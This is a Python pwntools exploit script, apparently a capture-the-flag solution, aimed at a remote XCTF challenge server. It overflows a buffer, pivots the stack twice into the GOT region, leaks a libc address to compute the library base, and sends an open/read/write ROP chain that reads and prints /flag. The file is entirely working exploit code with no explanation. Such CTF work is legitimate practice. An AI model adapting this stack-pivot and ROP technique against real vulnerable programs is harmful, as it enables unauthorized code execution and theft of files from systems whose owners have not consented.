#!/usr/bin/env python3
from pwn import *

context.log_level = 'debug'

# p = process('./pwn')
# p = gdb.debug('./pwn')
p = remote("pwn-17073eccfa.challenge.xctf.org.cn", 9999, ssl=True)

elf = ELF('./pwn')

p.send(b"AAA".ljust(0x50, b'\x00'))

main_read = 0x4012B8
syscall = 0x4012F3
setbuf_got = elf.got['setbuf']
new_stack2 = setbuf_got + 0x70
new_stack1 = new_stack2 + 0x70

# the first stack pivot to new_stack1
payload = b'A' * 0x70 + p64(new_stack1) + p64(main_read)
p.send(payload.ljust(0x200, b'\x00'))

# the second stack pivot to new_stack2 and reserve rop chain for the second stage
payload = p64(new_stack1) + p64(syscall) + p64(0) + p64(new_stack1) + p64(main_read) + b"A" * 0x48 + p64(new_stack2) + p64(main_read)
p.send(payload.ljust(0x200, b'\x00'))

# control the return value to 1
payload = b"A"
p.send(payload)

# leak libc base address
p.recvuntil(b"I say STOP doing this!\n")
read_libc = u64(p.recv(16)[8:])
print(f"read_libc: {hex(read_libc)}")
libc_elf = ELF('./libc.so.6')
libc_base = read_libc - libc_elf.symbols['read']
print(f"libc_base: {hex(libc_base)}")
libc_rop = ROP(libc_elf)
pop_rdx_rbp = 0x4012FC
pop_rdi = libc_base + libc_rop.find_gadget(['pop rdi', 'ret']).address
pop_rsi = libc_base + libc_rop.find_gadget(['pop rsi', 'ret']).address
libc_open = libc_base + libc_elf.symbols['open']
libc_read = libc_base + libc_elf.symbols['read']
libc_write = libc_base + libc_elf.symbols['write']

# overwrite the return address of read directly
payload = b"A" * 0x20 
flag = new_stack1 + 0x70
payload += p64(pop_rdi) + p64(flag) + p64(pop_rsi) + p64(0) + p64(pop_rdx_rbp) + p64(0) + p64(0) + p64(libc_open)
payload += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(flag) + p64(pop_rdx_rbp) + p64(0x100) + p64(0) + p64(libc_read)
payload += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(flag) + p64(pop_rdx_rbp) + p64(0x100) + p64(0) + p64(libc_write)
payload += b"/flag\x00"
p.send(payload)

p.interactive()